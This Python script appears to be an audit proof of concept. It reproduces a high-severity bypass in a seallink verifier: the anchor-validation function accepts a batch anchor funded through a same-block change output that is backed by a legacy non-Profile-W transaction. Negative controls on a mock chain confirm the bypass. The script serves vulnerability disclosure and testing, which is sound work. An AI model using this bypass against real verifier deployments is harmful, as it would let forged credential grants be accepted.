#!/usr/bin/env python3
"""PoC 04 (HIGH): Same-block & non-Profile-W funding ancestry bypass on 0x02 batch anchors.

Target: tools/seallink_verifier.py:12808-12824 (_verify_issuance_anchor_live)
Ref:    SPEC-02 §5.1 (D18-DEC-4 strict confirmed funding ancestry ph_i < a_h)

Demonstrates that for ANY 0x02 batch issuance anchor tx A at height a_h:
  `_verify_issuance_anchor_live` classifies ANY same-block funding tx F (ph_i == a_h)
  spending F:vout >= 1 with `chain.get_output(F, vout - 1) is not None` and
  `_tx_satisfies_witness_w(F)` as `is_batch_sib_linkage = True`, WITHOUT checking that
  F is a legitimate sibling seal tx AND WITHOUT checking F's own funding ancestry!
  Consequently, a same-block ordinary payment/change output F:vout=1 — even where F
  itself is funded by a same-block NON-Profile-W legacy P2PKH / SIGHASH_NONE tx M —
  completely bypasses D18-DEC-4 (`ph_i < a_h`) and Witness Profile W funding ancestry!

Exit code 0 iff exploit AND negative controls reproduce cleanly.
"""

from __future__ import annotations

import copy
import sys

from _audit_helpers import MAIN_GENESIS, add_name, add_tx, bh, clean_ch, h32, kp, make_chain, make_verifier, sl, sv, w_input


def main() -> int:
    ch = make_chain(tip_h=750500)
    k_iss_o, k_iss_g = kp("c04-iss-o"), kp("c04-iss-g")
    k_rec, k_seal, k_a, k_b, k_f = kp("c04-rec"), kp("c04-seal"), kp("c04-a"), kp("c04-b"), kp("c04-f")
    r_h = 749490
    a_h = 749500

    iss_reg = {"txid": h32("c04-iss-fu"), "vout": 0}
    iss_pin = {"name": "id/alice", "owner_policy": k_iss_o["owner_pol"], "registration": iss_reg}
    add_name(ch, "id/alice", iss_reg, k_iss_o["owner_pol"], {"link": {"grant": k_iss_g["xonly"]}}, first_h=748000, upd_h=748100)

    # Seal creation tx T at a_h - 1 (valid confirmed funding from default funder at tip-3500)
    seal_tx = h32("c04-seal-tx")
    add_tx(
        ch,
        seal_tx,
        a_h - 1,
        {
            "0": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000},  # revocation seal
            "1": {"script_pubkey_hex": k_seal["p2wpkh_spk"], "value_sat": 1000},  # linkage output (vout+1)
        },
        inputs=[w_input(ch)],
    )

    # Build a canonical schema-valid seallink-grant/1
    grant_p = {
        "capabilities": [{"action": "mail/read", "target": "mailbox:id/alice:inbox"}],
        "genesis": MAIN_GENESIS,
        "issuer": iss_pin,
        "min_depth": 1,
        "network": "main",
        "not_after_height": 755000,
        "not_before_height": 749400,
        "recent_block": {"hash": bh(r_h), "height": r_h},
        "recipient": {"key": k_rec["xonly"], "mode": "key"},
        "revocation": {
            "construction": "W",
            "mode": "seal",
            "seal": {"script_policy": k_seal["owner_pol"], "txid": seal_tx, "vout": 0},
        },
        "type": "seallink-grant/1",
    }
    grant_env = sl.sign_envelope(grant_p, [k_iss_g["sk"]])
    gid = sl.object_id(grant_p)
    iss_prep = {
        "genesis": MAIN_GENESIS,
        "grant_content_addr": sl.content_addr(grant_env),
        "grant_id": gid,
        "type": "seallink-issuance/1",
    }
    exp_digest = sl.signing_digest(iss_prep).hex()
    broot, bpfs = sl.build_merkle_tree([exp_digest])
    bproof = bpfs[exp_digest]

    # Non-Profile-W legacy P2PKH / SIGHASH_NONE tx M in the SAME BLOCK a_h!
    m_tx = h32("m-legacy-non-w")
    add_tx(
        ch,
        m_tx,
        a_h,
        {"0": {"script_pubkey_hex": k_f["p2wpkh_spk"], "value_sat": 50000}},
        inputs=[{
            "prev_txid": h32("unseen-legacy-parent"),
            "prev_vout": 0,
            "script_sig_hex": "4730440220" + ("11" * 32) + "0220" + ("22" * 32) + "02",  # legacy scriptSig + SIGHASH_NONE!
            "witness": [],
        }],
    )

    # Same-block NON-SLNK ordinary payment tx F at height a_h with 2 outputs (vout=0 payment, vout=1 change!)
    # F is funded by M (same-block non-Profile-W legacy tx!).
    f_tx = h32("f-same-block-change")
    add_tx(
        ch,
        f_tx,
        a_h,
        {
            "0": {"script_pubkey_hex": k_a["p2wpkh_spk"], "value_sat": 20000},
            "1": {"script_pubkey_hex": k_b["p2wpkh_spk"], "value_sat": 29000},
        },
        inputs=[w_input(ch, m_tx, 0, key_info=k_f)],
    )

    # 0x02 batch anchor tx A at height a_h spending linkage (seal_tx:1) + same-block F:vout=1!
    a_tx_02 = h32("anchor-0x02")
    add_tx(
        ch,
        a_tx_02,
        a_h,
        {},
        inputs=[
            w_input(ch, seal_tx, 1, key_info=k_seal),
            w_input(ch, f_tx, 1, key_info=k_b),  # same-block ordinary change output funded by non-W legacy M!
        ],
        opreturn_hex=sl.encode_opreturn(0x02, broot).hex(),
    )

    v = make_verifier()

    # POSITIVE CONTROL: 0x02 anchor funded by same-block F:vout=1 (F itself funded by same-block non-W legacy M) -> ADMITTED (None error)!
    pe_pos = {"batch_proof": bproof, "issuance_txid": a_tx_02}
    err_pos = v._verify_issuance_anchor_live(grant_env, pe_pos, clean_ch(ch), recent_height=r_h)
    print(f"[POS]   0x02 anchor funded by same-block F:vout=1 (F backed by non-W legacy M): err={err_pos!r}")
    assert err_pos is None, f"Expected bypass (err=None), got {err_pos!r}"

    # NEGATIVE CONTROL 1: Exact same 0x02 anchor funded by same-block F:vout=0 -> properly REFUSED CHAIN_TX_CONSTRUCTION
    ch_n1 = copy.deepcopy(ch)
    a_tx_v0 = h32("anchor-0x02-v0")
    add_tx(
        ch_n1,
        a_tx_v0,
        a_h,
        {},
        inputs=[
            w_input(ch_n1, seal_tx, 1, key_info=k_seal),
            w_input(ch_n1, f_tx, 0, key_info=k_a),
        ],
        opreturn_hex=sl.encode_opreturn(0x02, broot).hex(),
    )
    err_n1 = v._verify_issuance_anchor_live(grant_env, {"batch_proof": bproof, "issuance_txid": a_tx_v0}, clean_ch(ch_n1), recent_height=r_h)
    print(f"[NEG-1] 0x02 anchor funded by same-block F:vout=0: err={err_n1!r}")
    assert err_n1 == "CHAIN_TX_CONSTRUCTION", err_n1

    # NEGATIVE CONTROL 2: Exact same F:vout=1 funding a 0x01 single-item anchor -> properly REFUSED CHAIN_TX_CONSTRUCTION
    ch_n2 = copy.deepcopy(ch)
    a_tx_01 = h32("anchor-0x01")
    add_tx(
        ch_n2,
        a_tx_01,
        a_h,
        {},
        inputs=[
            w_input(ch_n2, seal_tx, 1, key_info=k_seal),
            w_input(ch_n2, f_tx, 1, key_info=k_b),
        ],
        opreturn_hex=sl.encode_opreturn(0x01, exp_digest).hex(),
    )
    err_n2 = v._verify_issuance_anchor_live(grant_env, {"issuance_txid": a_tx_01}, clean_ch(ch_n2), recent_height=r_h)
    print(f"[NEG-2] 0x01 anchor funded by same-block F:vout=1: err={err_n2!r}")
    assert err_n2 == "CHAIN_TX_CONSTRUCTION", err_n2

    print("SUCCESS: PoC 04 reproduced same-block & non-Profile-W funding ancestry bypass on 0x02 batch anchors.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
